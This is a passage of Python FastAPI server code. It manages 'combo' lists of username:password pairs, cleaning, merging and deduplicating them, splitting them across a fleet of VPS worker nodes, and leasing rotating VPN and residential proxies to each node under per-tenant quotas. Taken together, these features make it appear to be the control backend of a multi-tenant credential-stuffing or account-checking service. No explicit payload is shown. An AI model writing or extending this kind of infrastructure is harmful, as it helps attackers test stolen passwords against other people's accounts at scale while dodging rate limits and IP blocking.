            cname, cfp = _safe_files_subdir_path("files", save_clean_as, allow_add_ext=True, owner_user=eff_owner)
            await asyncio.to_thread(_write_bytes_atomic, cfp, ("\n".join(cleaned_list) + ("\n" if cleaned_list else "")).encode("utf-8"))
            res["saved_clean"] = cname
        if save_unchecked_as.strip():
            uname, ufp = _safe_files_subdir_path("files", save_unchecked_as, allow_add_ext=True, owner_user=eff_owner)
            await asyncio.to_thread(_write_bytes_atomic, ufp, ("\n".join(unchecked_list) + ("\n" if unchecked_list else "")).encode("utf-8"))
            res["saved_unchecked"] = uname
        return {"ok": True, **res}

    @app.post("/api/v1/files/server/split-push")
    async def split_push_server_file(body: ServerFileSplitPushBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        fname, fp = _safe_files_subdir_path("files", body.filename, owner_user=eff_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Server file not found")
        dedup_ids = list(dict.fromkeys(_validate_safe_id(v, "vps_id") for v in body.vps_ids))
        if not dedup_ids:
            raise HTTPException(status_code=400, detail="No VPS selected")
        matched_nodes = await _assert_vps_access(user, dedup_ids)
        by_id = {n["vps_id"]: n for n in matched_nodes}
        raw_text = await asyncio.to_thread(lambda: open(fp, "r", encoding="utf-8", errors="ignore").read())
        lines = clean_combos(raw_text)
        if not lines:
            raise HTTPException(status_code=400, detail="Server file has no valid combos")
        weights = {
            vid: (1 if body.split_strategy == "even" else int((by_id.get(vid) or {}).get("default_workers") or 3))
            for vid in dedup_ids
        }
        assignments = split_combos(lines, weights)
        base_stem = re.sub(r"[^A-Za-z0-9._-]+", "_", os.path.splitext(fname)[0]).strip("._-")[:32] or "split"
        pfx = re.sub(r"[^A-Za-z0-9._-]+", "_", body.target_prefix.strip()).strip("._-")[:20] if body.target_prefix.strip() else base_stem
        if body.run_now:
            per_vps_combos = {vid: "\n".join(assignments[vid]) + "\n" for vid in dedup_ids if assignments.get(vid)}
            return await _dispatch_job_internal(
                JobDispatchBody(
                    vps_ids=list(per_vps_combos.keys()),
                    mode="per_vps",
                    per_vps_combos=per_vps_combos,
                    args=body.args,
                    workers=body.workers,
                    two_tab=body.two_tab,
                    filename=fname,
                    distribute_vpn=body.distribute_vpn,
                    vpn_folders=body.vpn_folders,
                ),
                owner_user=eff_owner,
                user=user,
            )
        await asyncio.to_thread(_cleanup_old_staged, 86400.0, eff_owner)
        staged_plan: list[tuple[str, str, str, list[str]]] = []
        for vid in dedup_ids:
            chunk = assignments.get(vid) or []
            if not chunk:
                continue
            target_fn = _safe_txt_filename(f"{pfx}_{vid}.txt")
            staged_fn = _make_staged_name(target_fn)
            _, sfp = _safe_files_subdir_path("staged_uploads", staged_fn, owner_user=eff_owner)
            staged_plan.append((vid, target_fn, staged_fn, chunk))
            await asyncio.to_thread(_write_bytes_atomic, sfp, ("\n".join(chunk) + "\n").encode("utf-8"))
        queued = []
        counts = {}
        for vid, target_fn, staged_fn, chunk in staged_plan:
            cmd = await _push_command_to_node(
                vid,
                "PUT_FILE",
                {"scope": "input", "path": target_fn, "file_url": f"/api/v1/agent/staged/{staged_fn}", "overwrite": body.overwrite},
            )
            queued.append(cmd)
            counts[vid] = len(chunk)
        return {"ok": True, "filename": fname, "total_lines": len(lines), "counts": counts, "queued": queued}

    @app.post("/api/v1/files/server/merge")
    async def merge_or_subtract_server_files(body: ServerFilesMergeBody, user: dict = Depends(require_ui_auth)):
        eff_owner = _tenant_of(user)
        mode = (body.mode or "merge").strip().lower()
        if mode not in ("merge", "subtract"):
            raise HTTPException(status_code=400, detail="mode must be 'merge' or 'subtract'")
        unique_names = list(dict.fromkeys(str(fn) for fn in body.filenames if str(fn).strip()))
        if len(unique_names) < 2:
            raise HTTPException(status_code=400, detail="Select at least 2 distinct files")
        if len(unique_names) > 20:
            raise HTTPException(status_code=400, detail="Too many files (max 20)")
        paths = [_safe_files_subdir_path("files", fn, owner_user=eff_owner) for fn in unique_names]
        total_b = 0
        for fn, fp in paths:
            if not os.path.isfile(fp):
                raise HTTPException(status_code=404, detail=f"File not found: {fn}")
            total_b += os.path.getsize(fp)
        if total_b > 100 * 1024 * 1024:
            raise HTTPException(status_code=413, detail="Combined input files exceed 100MB limit")
        out_name, out_fp = _safe_files_subdir_path("files", body.output_name, allow_add_ext=True, owner_user=eff_owner)

        def _line_key(ln: str) -> str:
            if ":" in ln:
                u, p = ln.split(":", 1)
                return f"{u.strip().lower()}:{p.strip()}"
            return ln.strip().lower()

        def _combine() -> list[str]:
            texts = [open(fp, "r", encoding="utf-8", errors="ignore").read() for _, fp in paths]
            if mode == "subtract":
                base = clean_combos(texts[0])
                sub_keys = {_line_key(ln) for t in texts[1:] for ln in clean_combos(t)}
                out = []
                seen = set()
                for ln in base:
                    k = _line_key(ln)
                    if k in sub_keys or (body.dedup and k in seen):
                        continue
                    seen.add(k)
                    out.append(ln)
                return out
            merged: list[str] = []
            seen: set[str] = set()
            for t in texts:
                for ln in clean_combos(t):
                    k = _line_key(ln)
                    if body.dedup and k in seen:
                        continue
                    seen.add(k)
                    merged.append(ln)
            return merged

        result_lines = await asyncio.to_thread(_combine)
        await asyncio.to_thread(_write_bytes_atomic, out_fp, ("\n".join(result_lines) + ("\n" if result_lines else "")).encode("utf-8"))
        return {"ok": True, "filename": out_name, "lines": len(result_lines), "mode": mode}

    @app.get("/api/v1/agent/combo/{job_id}/{target_vps_id}")
    async def download_combo(job_id: str, target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        jid = _validate_safe_id(job_id, "job_id")
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        j = await db.get_job(jid)
        j_owner = str((j or {}).get("owner_user") or "")
        if j is not None and j_owner and j_owner != agent_owner:
            raise HTTPException(status_code=403, detail="Forbidden")
        fp = os.path.join(_tenant_subdir(agent_owner, "jobs"), jid, f"{vps_id}.txt")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Combo chunk not found")
        return FileResponse(fp, media_type="text/plain; charset=utf-8")

    @app.get("/api/v1/agent/restore-progress/{target_vps_id}")
    async def download_restore_progress(target_vps_id: str, vps_id: str = Depends(require_agent_auth)):
        _validate_safe_id(target_vps_id, "vps_id")
        if target_vps_id != vps_id:
            raise HTTPException(status_code=403, detail="Forbidden")
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        fp = os.path.join(_tenant_subdir(agent_owner, "restore_bundles"), f"{vps_id}.zip")
        if not os.path.isfile(fp) and agent_owner == resolved_user:
            fp = os.path.join(base_data, "restore_bundles", f"{vps_id}.zip")
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Restore bundle not found")
        return FileResponse(fp, media_type="application/zip")

    @app.get("/api/v1/agent/files/{filename}")
    async def agent_download_library_file(filename: str, vps_id: str = Depends(require_agent_auth)):
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        fname, fp = _safe_files_subdir_path("files", filename, owner_user=agent_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Library file not found")
        return FileResponse(fp, media_type="text/plain; charset=utf-8", filename=fname)

    @app.get("/api/v1/agent/staged/{filename}")
    async def agent_download_staged_file(filename: str, vps_id: str = Depends(require_agent_auth)):
        agent_owner = await db.get_node_owner(vps_id) or resolved_user
        fname, fp = _safe_files_subdir_path("staged_uploads", filename, owner_user=agent_owner)
        if not os.path.isfile(fp):
            raise HTTPException(status_code=404, detail="Staged file not found")
        return FileResponse(fp, media_type="text/plain; charset=utf-8", filename=fname)

    async def _broker_owner_and_user(vps_id: str) -> tuple[str, dict | None]:
        eff_owner = await db.get_node_owner(vps_id) or resolved_user
        u_rec = await db.get_user(eff_owner)
        is_own = bool(u_rec and str(u_rec.get("role") or "") == "owner")
        if eff_owner != resolved_user and not is_own:
            exp_at = float((u_rec or {}).get("expires_at") or 0.0)
            if u_rec is None or str(u_rec.get("status") or "") != "active" or (exp_at > 0 and exp_at <= time.time()):
                await _release_broker_leases(owner_user=eff_owner)
                raise HTTPException(status_code=403, detail="Account suspended or expired")
        return eff_owner, u_rec

    def _prune_expired_broker_leases_locked(now_wall: float) -> bool:
        expired = [k for k, v in active_broker_leases.items() if float(v.get("expires_at") or 0.0) <= now_wall]
        for xlid in expired:
            _pop_broker_lease_locked(xlid)
        return bool(expired)

    async def _reconcile_broker_leases_from_gw() -> None:
        async with broker_reconcile_lock:
            now_m = time.monotonic()
            if broker_reconcile_state["last_t"] > 0 and (now_m - broker_reconcile_state["last_t"]) < 3.0:
                return
            broker_reconcile_state["last_t"] = now_m
            snap_started = time.time()
            pool = _resolve_gw_pool()
            if _proxy_only_no_gw(pool):
                return
            if len(pool) > 1:
                results = await _fetch_pool_statuses(pool, timeout_s=5.0)
            else:
                g0_url = pool[0]["url"] if pool else ""
                try:
                    st, gw_st = await _gw_http_call("GET", "/status", None, timeout_s=5.0)
                    results = [({"url": g0_url, "token": ""}, st, gw_st if isinstance(gw_st, dict) else {})]
                except Exception as exc:
                    LOG.warning("Broker lease reconcile skipped: %s", exc)
                    return
            now_w = time.time()
            ok_gws: set[str] = set()
            rebuilt: dict[str, dict] = {}
            tot_gw_max = 0
            tot_gw_act = 0
            for g_info, st, gw_st in results:
                if st != 200 or not isinstance(gw_st, dict) or not isinstance(gw_st.get("leases"), list):
                    continue
                g_url = str(g_info.get("url") or "").rstrip("/")
                ok_gws.add(g_url)
                tot_gw_max += int(gw_st.get("max_slots") or 0)
                tot_gw_act += int(gw_st.get("active_slots") or 0)
                for x in gw_st["leases"]:
                    if not isinstance(x, dict):
                        continue
                    xlid = str(x.get("lease_id") or "").strip()
                    cli = str(x.get("client") or "").strip()
                    if not xlid or ":" not in cli:
                        continue
                    own_p, vid_p = cli.split(":", 1)
                    own_p, vid_p = own_p.strip(), vid_p.strip()
                    ten_p = str(x.get("tenant") or "").strip()
                    if not own_p or not vid_p or (ten_p and ten_p != own_p):
                        continue
                    if x.get("expires_at") is not None:
                        exp_p = float(x["expires_at"])
                    elif x.get("rem_ttl_s") is not None:
                        exp_p = now_w + float(x["rem_ttl_s"])
                    else:
                        exp_p = now_w + 120.0
                    if exp_p > now_w:
                        vcnt = int(x.get("count") or 0)
                        rebuilt[xlid] = {
                            "owner": own_p,
                            "vps_id": vid_p,
                            "count": vcnt,
                            "vpn_count": vcnt,
                            "expires_at": exp_p,
                            "gw_url": g_url,
                            "mode": "vpn",
                        }
            if not ok_gws:
                return
            primary_url = pool[0]["url"] if pool else ""
            async with broker_lock:
                merged: dict[str, dict] = {}
                for xlid, cur_rec in active_broker_leases.items():
                    if xlid in rebuilt:
                        if cur_rec.get("mode") == "hybrid":
                            di_old = list(cur_rec.get("di_slots") or [])
                            vcnt_n = int(rebuilt[xlid].get("count") or cur_rec.get("vpn_count") or 0)
                            rebuilt[xlid].update({
                                "mode": "hybrid",
                                "vpn_count": vcnt_n,
                                "di_slots": di_old,
                                "count": vcnt_n + len(di_old),
                                "slots": list(cur_rec.get("slots") or []),
                                "created_at": float(cur_rec.get("created_at") or now_w),
                                "last_tx": max(0, int(cur_rec.get("last_tx") or 0)),
                                "last_rx": max(0, int(cur_rec.get("last_rx") or 0)),
                            })
                        elif cur_rec.get("created_at"):
                            rebuilt[xlid]["created_at"] = float(cur_rec["created_at"])
                        continue
                    if cur_rec.get("mode") == "dataimpulse":
                        merged[xlid] = cur_rec
                        continue
                    rec_gw = str(cur_rec.get("gw_url") or "").rstrip("/")
                    eff_gw = rec_gw or primary_url
                    if float(cur_rec.get("created_at") or 0.0) >= snap_started or (len(pool) > 1 and eff_gw not in ok_gws):
                        merged[xlid] = cur_rec
                    elif cur_rec.get("mode") == "hybrid":
                        _recent_closed_leases[xlid] = (
                            max(0, int(cur_rec.get("last_tx") or 0)),
                            max(0, int(cur_rec.get("last_rx") or 0)),
                            now_w,
                            str(cur_rec.get("vps_id") or ""),
                            bool(cur_rec.get("own_proxy")),
                        )
                merged.update(rebuilt)
                active_broker_leases.clear()
                active_broker_leases.update(merged)
                if tot_gw_max > 0:
                    _update_gw_cap_locked(tot_gw_max, tot_gw_act, now_w)
                _save_broker_leases_locked()

    async def _verify_or_reconcile_broker_lease(lid: str, eff_owner: str, vps_id: str, *, pop: bool = False) -> JSONResponse | None:
        async with broker_lock:
            _prune_expired_broker_leases_locked(time.time())
            rec = active_broker_leases.get(lid)
        if rec is None:
            if not lid.startswith("di_"):
                await _reconcile_broker_leases_from_gw()
            async with broker_lock:
                _prune_expired_broker_leases_locked(time.time())
                rec = active_broker_leases.get(lid)
                if rec is None:
                    return JSONResponse(
                        status_code=404,
                        content={"ok": False, "error": "Lease expired or not found", "detail": "Lease expired or not found"},
                    )
                if rec.get("owner") != eff_owner or rec.get("vps_id") != vps_id:
                    raise HTTPException(status_code=403, detail="Lease ownership mismatch")
                if pop:
                    _pop_broker_lease_locked(lid)
                    _save_broker_leases_locked()
                return None
        async with broker_lock:
            rec2 = active_broker_leases.get(lid)
            if rec2 is None:
                return JSONResponse(
                    status_code=404,
                    content={"ok": False, "error": "Lease expired or not found", "detail": "Lease expired or not found"},
                )
            if rec2.get("owner") != eff_owner or rec2.get("vps_id") != vps_id:
                raise HTTPException(status_code=403, detail="Lease ownership mismatch")
            if pop:
                _pop_broker_lease_locked(lid)
                _save_broker_leases_locked()
        return None

    async def _gw_retry_sleep() -> None:
        fn = getattr(app.state, "gw_retry_sleep_fn", None)
        if fn is not None:
            await fn()
            return
        await asyncio.sleep(random.uniform(0.5, 1.5))

    def _per_node_vpn_target_locked(count: int, vps_id: str = "") -> int:
        hyb_active = bool(hybrid_cfg.get("enabled") and hybrid_cfg.get("proxies")) and not _hybrid_quota_exceeded_locked()
        proxy_pins = set(hybrid_cfg.get("proxy_only_vps") or [])
        if hyb_active and (int(hybrid_cfg.get("max_vpn_slots") or 0) < 0 or (vps_id and vps_id in proxy_pins)):
            return 0
        pn_pct = int(hybrid_cfg.get("per_node_vpn_pct") or 0)
        if 0 < pn_pct < 100 and count >= 2 and hyb_active:
            return max(1, min(count - 1, (count * pn_pct + 99) // 100))
        return count

    def _should_promote_to_vpn_locked(rec: dict, now_w: float) -> bool:
        tot_cnt = max(1, int(rec.get("count") or 0))
        want_vpn = _per_node_vpn_target_locked(tot_cnt, vps_id=str(rec.get("vps_id") or ""))
        need_more = max(0, want_vpn - _lease_vpn_count(rec))
        if need_more <= 0:
            return False
        created_at = float(rec.get("created_at") or 0.0)
        if created_at <= 0.0 or (now_w - created_at) < 300.0:
            return False
        free_since = float(_vpn_free_since.get("since") or 0.0)
        free_now = int(_vpn_free_since.get("free_slots") or 0)
        last_prom = float(_vpn_free_since.get("last_promote_ts") or 0.0)
        if free_since > 0.0 and (now_w - free_since) >= 60.0 and free_now >= need_more and (now_w - last_prom) >= 30.0:
            _vpn_free_since["last_promote_ts"] = now_w
            return True
        return False

    @app.get("/api/v1/agent/vpn/status")
    async def agent_vpn_status(vps_id: str = Depends(require_agent_auth)):
        eff_owner, u_rec = await _broker_owner_and_user(vps_id)
        is_own = bool(u_rec and str(u_rec.get("role") or "") == "owner") or (eff_owner == resolved_user)
        if not is_own:
            vp_cfg_st = await db.get_user_proxy_cfg(eff_owner)
            if vp_cfg_st.get("proxies"):
                return {"ok": True, "max_slots": 32, "active_slots": 0, "hybrid_enabled": True, "own_proxy": True}
        async with broker_lock:
            hyb_ready = bool(hybrid_cfg.get("enabled") and hybrid_cfg.get("proxies") and not _hybrid_quota_exceeded_locked())
        pool = _resolve_gw_pool()
        gw_ok = True
        if _proxy_only_no_gw(pool) and hyb_ready:
            gw_ok = False
            gw_max = gw_active = 0
        elif len(pool) > 1:
            results = await _fetch_pool_statuses(pool, timeout_s=8.0)
            ok_rows = [st for _, sc, st in results if 200 <= sc < 300 and isinstance(st, dict) and st.get("ok", True)]
            if not ok_rows:
                if not hyb_ready:
                    return JSONResponse(status_code=502, content={"ok": False, "error": "VPN gateway unreachable"})
                gw_ok = False
                gw_max = gw_active = 0
            else:
                gw_max = sum(int(st.get("max_slots") or 0) for st in ok_rows)
                gw_active = sum(int(st.get("active_slots") or 0) for st in ok_rows)
        else:
            status, gw_resp = await _gw_http_call("GET", "/status", None, timeout_s=8.0, retries=1)
            if not (200 <= status < 300) or not isinstance(gw_resp, dict):
                if not hyb_ready:
                    return JSONResponse(status_code=status, content=gw_resp if isinstance(gw_resp, dict) else {"ok": False})
                gw_ok = False
                gw_max = gw_active = 0
            else:
                gw_max = int(gw_resp.get("max_slots") or 0)
                gw_active = int(gw_resp.get("active_slots") or 0)
        if gw_ok and gw_max > 0:
            async with broker_lock:
                _update_gw_cap_locked(gw_max, gw_active)
        gw_avail = max(0, gw_max - gw_active)
        if hyb_ready:
            gw_avail = max(gw_avail, 128)
            if not gw_ok:
                gw_max = 128
        if not is_own:
            async with broker_lock:
                _prune_expired_broker_leases_locked(time.time())
                used_other = sum(
                    int(v.get("count") or 0)
                    for v in active_broker_leases.values()
                    if v.get("owner") == eff_owner and v.get("vps_id") != vps_id
                )
            t_max = int((u_rec or {}).get("max_vpn_slots") or 0)
            t_avail = max(0, t_max - used_other)
            cap = min(gw_avail, t_avail)
            return {"ok": True, "max_slots": cap, "active_slots": 0, "hybrid_enabled": hyb_ready}
        return {"ok": True, "max_slots": gw_max, "active_slots": gw_active, "hybrid_enabled": hyb_ready}

    @app.post("/api/v1/agent/vpn/lease")
    async def agent_vpn_lease(request: Request, vps_id: str = Depends(require_agent_auth)):
        try:
            body = await request.json()
        except Exception as exc:
            raise HTTPException(status_code=400, detail="Invalid JSON body") from exc
        if not isinstance(body, dict):
            raise HTTPException(status_code=400, detail="JSON object required")
        count = body.get("count")
        if not isinstance(count, int) or isinstance(count, bool) or count < 1 or count > 128:
            raise HTTPException(status_code=400, detail="count must be an integer 1..128")
        eff_owner, u_rec = await _broker_owner_and_user(vps_id)
        is_own = bool(u_rec and str(u_rec.get("role") or "") == "owner") or (eff_owner == resolved_user)
        replace_flag = bool(body.get("replace_client"))
        if not is_own:
            vp_cfg = await db.get_user_proxy_cfg(eff_owner)
            if vp_cfg.get("proxies"):
                if count > 32:
                    raise HTTPException(status_code=403, detail=f"BYOP per-VPS slot limit is 32 (requested {count})")
                try:
                    ttl_v = max(30, min(600, int(body.get("ttl_s", 600))))
                except (TypeError, ValueError):
                    ttl_v = 600
                max_vps_u = int((u_rec or {}).get("max_vps") or 0)
                old_vpn_rel: list[tuple[str, str]] = []
                async with broker_lock:
                    _prune_expired_broker_leases_locked(time.time())
                    active_vids = {
                        str(v.get("vps_id") or "")
                        for v in active_broker_leases.values()
                        if v.get("owner") == eff_owner and v.get("vps_id")
                    }
                    if vps_id not in active_vids and len(active_vids) >= max_vps_u:
                        raise HTTPException(
                            status_code=403,
                            detail=f"VIP VPS lease limit reached ({len(active_vids)}/{max_vps_u})",
                        )
                    vip_proxies = [
                        _mint_hybrid_slot_proxy(
                            vp_cfg["proxies"],
                            i,
                            region_mode=vp_cfg.get("region_mode"),
                            protocol=vp_cfg.get("protocol"),
                            track_stats=False,
                        )
                        for i in range(count)
                    ]
                    if replace_flag:
                        for old_lid in [
                            k for k, v in active_broker_leases.items()
                            if v.get("owner") == eff_owner and v.get("vps_id") == vps_id
                        ]:
                            prev_rec = _pop_broker_lease_locked(old_lid)
                            if prev_rec and prev_rec.get("mode") != "dataimpulse":
                                old_vpn_rel.append((old_lid, str(prev_rec.get("gw_url") or "")))
                    vip_lid = f"di_vip_{secrets.token_hex(8)}"
                    now_c = time.time()
                    vip_exp = now_c + float(ttl_v)
                    active_broker_leases[vip_lid] = {
                        "owner": eff_owner,
                        "vps_id": vps_id,
                        "count": len(vip_proxies),
                        "vpn_count": 0,
                        "di_slots": vip_proxies,
                        "expires_at": vip_exp,
                        "created_at": now_c,
                        "gw_url": "vip:byop",
                        "mode": "dataimpulse",
                        "own_proxy": True,
                        "slots": vip_proxies,
                        "last_tx": 0,
                        "last_rx": 0,
                    }
                    _save_broker_leases_locked(force=True)
                pool_v = _resolve_gw_pool()
                for old_lid, prev_g in old_vpn_rel:
                    tu, tt = _lookup_gw_creds(prev_g) if prev_g else ("", "")
                    with contextlib.suppress(Exception):
                        await _gw_http_call(
                            "POST", "/release", {"lease_id": old_lid}, timeout_s=10.0, retries=1,
                            gw_url_override=(tu if len(pool_v) > 1 and tu else ""),
                            gw_tok_override=(tt if len(pool_v) > 1 and tu else ""),
                        )
                return JSONResponse(
                    status_code=200,
                    content={
                        "lease_id": vip_lid,
                        "proxies": vip_proxies,
                        "slot_modes": ["dataimpulse"] * len(vip_proxies),
                        "expires_at": vip_exp,
                        "mode": "dataimpulse",
                        "own_proxy": True,
                        "metered": True,
                    },
                )
        reserved_pending = False
        reserved_vpn = 0
        owner_node_count = await db.count_nodes(eff_owner) if is_own else 0
        try:
            async with broker_lock:
                _prune_expired_broker_leases_locked(time.time())
                used_other = sum(
                    int(v.get("count") or 0)
                    for v in active_broker_leases.values()
                    if v.get("owner") == eff_owner and not (replace_flag and v.get("vps_id") == vps_id)
                )
                pend = int(pending_broker_slots.get(eff_owner) or 0)
                if not is_own:
                    max_slots = int((u_rec or {}).get("max_vpn_slots") or 0)
                    if used_other + pend + count > max_slots:
                        raise HTTPException(
                            status_code=403,
                            detail=f"VPN slot quota exceeded ({used_other + pend} used + {count} requested > {max_slots})",
                        )
                pending_broker_slots[eff_owner] = pend + count
                reserved_pending = True
                hyb_enabled_pre = bool(hybrid_cfg.get("enabled") and hybrid_cfg.get("proxies"))
                hyb_max_vpn_pre = int(hybrid_cfg.get("max_vpn_slots") or 0)
                cap_stale = (int(_gw_cap_cache.get("max_slots") or 0) <= 0) or (
                    abs(time.time() - float(_gw_cap_cache.get("updated_at") or 0.0)) >= 15.0
                )

            raw_ttl = body.get("ttl_s", 600)
            try:
                ttl_s = int(raw_ttl)
            except (TypeError, ValueError):
                ttl_s = 600
            max_ttl = 3600 if is_own else 600
            ttl_s = max(30, min(max_ttl, ttl_s))
            pool = _resolve_gw_pool()
            chosen_gw_url = pool[0]["url"] if pool else ""
            chosen_gw_tok = pool[0]["token"] if pool else ""

            if ((hyb_enabled_pre and hyb_max_vpn_pre == 0) or (is_own and owner_node_count >= 10)) and pool and cap_stale:
                await _refresh_gw_cap(pool, timeout_s=3.0)

            async with broker_lock:
                _prune_expired_broker_leases_locked(time.time())
                hyb_cfg_on = bool(hybrid_cfg.get("enabled") and hybrid_cfg.get("proxies"))
                hyb_quota_hit = hyb_cfg_on and _hybrid_quota_exceeded_locked()
                hyb_max_vpn = int(hybrid_cfg.get("max_vpn_slots") or 0) if bool(hybrid_cfg.get("enabled")) else 0
                proxy_pins = set(hybrid_cfg.get("proxy_only_vps") or [])
                vpn_disallowed = hyb_cfg_on and (hyb_max_vpn < 0 or (vps_id in proxy_pins) or _proxy_only_no_gw(pool))
                if hyb_quota_hit and vpn_disallowed:
                    return JSONResponse(
                        status_code=403,
                        content={
                            "ok": False,
                            "error": "Hybrid DataImpulse quota limit reached",
                            "error_code": "quota_exceeded",
                        },
                    )
                hyb_enabled = hyb_cfg_on and not hyb_quota_hit
                vpn_used_now = sum(
                    _lease_vpn_count(v)
                    for v in active_broker_leases.values()
                    if v.get("mode") != "dataimpulse"
                    and not (replace_flag and v.get("owner") == eff_owner and v.get("vps_id") == vps_id)
                ) + pending_vpn_slots[0]
                gw_max_known = int(_gw_cap_cache.get("max_slots") or 0)
                per_node_vpn_cap: int | None = None
                if is_own and owner_node_count >= 10 and gw_max_known >= 20:
                    gw_usable_k = max(1, gw_max_known - 1)
                    def_w_cap = max(1, min(30, int(auto_idle_cfg.get("default_workers") or 3)))
                    fair_share = max(2, gw_usable_k // max(1, owner_node_count))
                    per_node_vpn_cap = max(3, min(def_w_cap + 1, fair_share))
                if hyb_max_vpn < 0:
                    vpn_budget: int | None = 0
                elif hyb_max_vpn > 0:
                    vpn_budget = hyb_max_vpn
                elif gw_max_known > 0:
                    vpn_budget = max(0, gw_max_known - 1)
                else:
                    vpn_budget = None
                if hyb_enabled:
                    if _proxy_only_no_gw(pool):
                        vpn_req = 0
                    else:
                        node_vpn_cap = _per_node_vpn_target_locked(count, vps_id=vps_id)
                        if per_node_vpn_cap is not None:
                            node_vpn_cap = min(node_vpn_cap, per_node_vpn_cap)
                        vpn_req = min(node_vpn_cap, max(0, vpn_budget - vpn_used_now)) if vpn_budget is not None else node_vpn_cap
                else:
                    req_target = min(count, per_node_vpn_cap) if per_node_vpn_cap is not None else count
                    if req_target < count:
                        LOG.warning(
                            "Capped VPN lease for %s from %d -> %d slots (fleet=%d, gw_usable=%d)",
                            vps_id, count, req_target, owner_node_count, max(0, gw_max_known - 1),
                        )
                    if gw_max_known > 1 and (vpn_used_now + req_target) > (gw_max_known - 1):
                        if body.get("allow_partial"):
                            vpn_req = max(0, (gw_max_known - 1) - vpn_used_now)
                        else:
                            vpn_req = 0
                    else:
                        vpn_req = req_target
                if vpn_req > 0:
                    reserved_vpn = vpn_req
                    pending_vpn_slots[0] += reserved_vpn

            fwd: dict[str, object] = {
                "count": max(1, vpn_req),
                "ttl_s": ttl_s,
                "replace_client": replace_flag,
                "client": f"{eff_owner}:{vps_id}",
                "tenant": eff_owner,
            }
            if hyb_enabled or body.get("allow_partial"):
                fwd["allow_partial"] = True
            for opt_k in ("providers", "region"):
                if opt_k in body and body[opt_k] is not None:
                    fwd[opt_k] = body[opt_k]

            if vpn_req <= 0:
                if hyb_enabled:
                    status, gw_resp = 409, {"ok": False, "error": "VPN threshold reached; overflowing to hybrid"}
                else:
                    status, gw_resp = 409, {"ok": False, "error": "VPN capacity full (1 slot reserved for lookup)"}
            elif len(pool) > 1:
                status, gw_resp = 502, {"ok": False, "error": "VPN gateway unreachable"}
                for _att in range(2):
                    if _att > 0:
                        if await request.is_disconnected():
                            return JSONResponse(status_code=499, content={"ok": False, "error": "client disconnected"})
                        await _gw_retry_sleep()
                    p_stats = await _fetch_pool_statuses(pool, timeout_s=3.0)
                    ranked: list[tuple[int, int, dict[str, str]]] = []
                    ok_max = ok_act = 0
                    for g, sc, st in p_stats:
                        if 200 <= sc < 300 and isinstance(st, dict) and st.get("ok", True):
                            gm = int(st.get("max_slots") or 0)
                            ga = int(st.get("active_slots") or 0)
                            ok_max += gm
                            ok_act += ga
                            free_s = max(0, gm - ga)
                            ranked.append((1 if free_s >= vpn_req else 0, free_s, g))
                    if ok_max > 0:
                        async with broker_lock:
                            _update_gw_cap_locked(ok_max, ok_act)
                    ranked.sort(key=lambda x: (x[0], x[1]), reverse=True)
                    candidates = [g for _, _, g in ranked] or list(pool)
                    status, gw_resp = 502, {"ok": False, "error": "VPN gateway unreachable"}
                    for cand in candidates:
                        status, gw_resp = await _gw_http_call(
                            "POST", "/lease", fwd, timeout_s=180.0, retries=1,
                            gw_url_override=cand["url"], gw_tok_override=cand["token"],
                        )
                        if 200 <= status < 300 and isinstance(gw_resp, dict) and gw_resp.get("lease_id"):
                            chosen_gw_url, chosen_gw_tok = cand["url"], cand["token"]
                            break
                    if status not in (502, 503):
                        break
            else:
                status, gw_resp = 502, {"ok": False, "error": "VPN gateway unreachable"}
                for _att in range(2):
                    if _att > 0:
                        if await request.is_disconnected():
                            return JSONResponse(status_code=499, content={"ok": False, "error": "client disconnected"})
                        await _gw_retry_sleep()
                    status, gw_resp = await _gw_http_call("POST", "/lease", fwd, timeout_s=180.0, retries=1)
                    if status not in (502, 503):
                        break
                if hyb_enabled and status == 409 and vpn_req > 1 and isinstance(gw_resp, dict):
                    m_av = re.search(r"available\s+(\d+)", str(gw_resp.get("error") or ""))
                    if m_av:
                        av_n = int(m_av.group(1))
                        if 1 <= av_n < vpn_req:
                            fwd_p = dict(fwd)
                            fwd_p["count"] = av_n
                            status, gw_resp = await _gw_http_call("POST", "/lease", fwd_p, timeout_s=180.0, retries=1)

            vpn_ok = bool(200 <= status < 300 and isinstance(gw_resp, dict) and gw_resp.get("lease_id"))
            vpn_proxies = [str(p) for p in (gw_resp.get("proxies") or []) if p] if vpn_ok else []
            got = len(vpn_proxies)

            if vpn_ok and got > 0:
                new_lid = str(gw_resp["lease_id"])
                if await request.is_disconnected():
                    with contextlib.suppress(Exception):
                        await _gw_http_call(
                            "POST", "/release", {"lease_id": new_lid}, timeout_s=10.0, retries=1,
                            gw_url_override=(chosen_gw_url if len(pool) > 1 else ""),
                            gw_tok_override=(chosen_gw_tok if len(pool) > 1 else ""),
                        )
                    return JSONResponse(status_code=499, content={"ok": False, "error": "client disconnected"})
                u_now = await db.get_user(eff_owner)
                if eff_owner != resolved_user and not is_own:
                    exp_now = float((u_now or {}).get("expires_at") or 0.0)
                    if u_now is None or str(u_now.get("status") or "") != "active" or (exp_now > 0 and exp_now <= time.time()):
                        with contextlib.suppress(Exception):
                            await _gw_http_call(
                                "POST", "/release", {"lease_id": new_lid}, timeout_s=10.0,
                                gw_url_override=(chosen_gw_url if len(pool) > 1 else ""),
                                gw_tok_override=(chosen_gw_tok if len(pool) > 1 else ""),
                            )
                        raise HTTPException(status_code=403, detail="Account suspended or expired")
                old_cross_gw: list[tuple[str, str]] = []
                exp_at = float(gw_resp.get("expires_at") or (time.time() + float(ttl_s)))
                now_c = time.time()
                async with broker_lock:
                    if reserved_vpn > 0:
                        pending_vpn_slots[0] = max(0, pending_vpn_slots[0] - reserved_vpn)
                        reserved_vpn = 0
                    if replace_flag:
                        for old_lid in [
                            k for k, v in active_broker_leases.items()
                            if v.get("owner") == eff_owner and v.get("vps_id") == vps_id
                        ]:
                            prev_rec = _pop_broker_lease_locked(old_lid)
                            prev_g = str((prev_rec or {}).get("gw_url") or "")
